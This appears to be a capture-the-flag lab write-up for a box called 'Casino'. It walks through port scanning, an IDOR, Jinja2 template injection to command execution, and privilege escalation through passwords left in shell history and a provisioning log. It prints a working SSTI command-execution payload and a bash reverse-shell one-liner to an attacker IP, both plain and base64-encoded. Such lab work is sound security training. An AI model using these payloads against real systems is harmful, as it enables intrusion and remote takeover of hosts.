# Casino

*lab link: https://www.hacksmarter.org/courses/cc04f9ec-35e3-4065-b972-9d0b84a7b371*
### Ports enumeration

rustscan:
```bash
rustscan -a 10.1.227.211 -g -- -Pn                             
10.1.227.211 -> [22,80,2222]
```

nmap:
```bash
sudo nmap -sTCV -Pn -open -T4 10.1.227.211 -p 22,80,2222                 
[sudo] password for kali: 
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-27 15:52 -0400
Nmap scan report for 10.1.227.211
Host is up (0.027s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 26:66:1d:af:b6:37:23:f4:f9:a8:26:41:7d:16:27:30 (ECDSA)
|_  256 3d:00:de:c9:d6:32:c2:be:ef:30:32:f9:a6:59:9b:56 (ED25519)
80/tcp   open  http    Werkzeug httpd 3.1.8 (Python 3.10.18)
|_http-server-header: Werkzeug/3.1.8 Python/3.10.18
| http-title: Hack Smarter World - Guest WiFi & Portal
|_Requested resource was /login
2222/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u7 (protocol 2.0)
| ssh-hostkey: 
|   3072 7d:c5:f5:ba:03:3e:f0:76:5c:9d:47:b6:39:b5:c7:a4 (RSA)
|   256 ed:5d:fa:ea:74:a0:56:b1:39:59:fc:c5:22:1e:5e:bd (ECDSA)
|_  256 50:31:d9:54:80:42:b8:44:cb:40:66:ea:cf:8f:cf:37 (ED25519)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

### web service enumeration

Since we have a "HTTP" service on port 80 lets try to enumerate possible paths using "feroxbuter".
```bash
feroxbuster --url http://10.1.227.211 -w ~/tools/wordlist/big2_ah9bf3.txt -C 404 
```
![[Pasted image 20260830084855.png]]

investigating the following path, we can notice a commented source mapping url.
![[Pasted image 20260830085537.png]]

Accessing to the resource, we can see a JS function that check the room status by calling into an API.![[Pasted image 20260830085753.png]]

### IDOR 

We can request the API for occupied rooms. And we get all rooms with their guest names.
![[Pasted image 20260830090223.png]]

We can now access to the guest dashboard using one of the combination we previously found.
![[Pasted image 20260830090821.png]]

### RCE

We can change the guest name in "/profile"
![[Pasted image 20260830092351.png]]

And "Wappalizer" dected a Python stack in this webpage.
![[Pasted image 20260830092646.png]]

So lets test SSTI.

From injecting the following payload, we can deduct the the template is "ninja2"

![[Pasted image 20260830120532.png]]

We can execute command on the target machine using this payload.
```python
{{config.__class__.__init__.__globals__['os'].popen('id').read() }}
```

![[Pasted image 20260830120445.png]]

And to get an reverse shell, we ca craft a simpe bash reverse shell command. but trying directly didn't work.

```bash
/bin/bash -i >& /dev/tcp/10.200.87.86/443 0>&1
```

So instead we need echo it encrypted to base64, dycrypt it and then pass it bash.
```bash
echo L2Jpbi9iYXNoIC1pID4mIC9kZXYvdGNwLzEwLjIwMC44Ny44Ni80NDMgMD4mMQ== | base64 -d | bash
```

Which give us the following payload:
```python
{{config.__class__.__init__.__globals__['os'].popen('echo L2Jpbi9iYXNoIC1pID4mIC9kZXYvdGNwLzEwLjIwMC44Ny44Ni80NDMgMD4mMQ== | base64 -d | bash').read() }}
```

![[Pasted image 20260830123827.png]]

And we got the reverse shell as "www-data" user:
![[Pasted image 20260830123904.png]]

### Pivoting and PrivEsc.

We can find 2 users and we read on both of there home directory.
![[Pasted image 20260830145212.png]]

We can read "george" ssh privcate key.
![[Pasted image 20260830145456.png]]

but the pivot vector is the history file, where we can see in clear "david" password.
![[Pasted image 20260830145654.png]]

And it worked, that was his actual password.
![[Pasted image 20260830124549.png]]

"david" is member of "4(adm)" group, which mean that he have all access to system logs in "/var/log/" directory.

After manually accessing every file we can find the root password in "provisioning.log" file

![[Pasted image 20260830125641.png]]

And the password is still correct.Now, we are ROOT!
![[Pasted image 20260830150102.png]]


Happy Hunting!

---
references:
https://hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/index.html
https://securitycipher.com/docs/security/vulnerability-explain/server-side-template-injection-ssti/
https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection
https://portswigger.net/research/server-side-template-injection
https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection
https://linuxvox.com/blog/adm-group-linux/

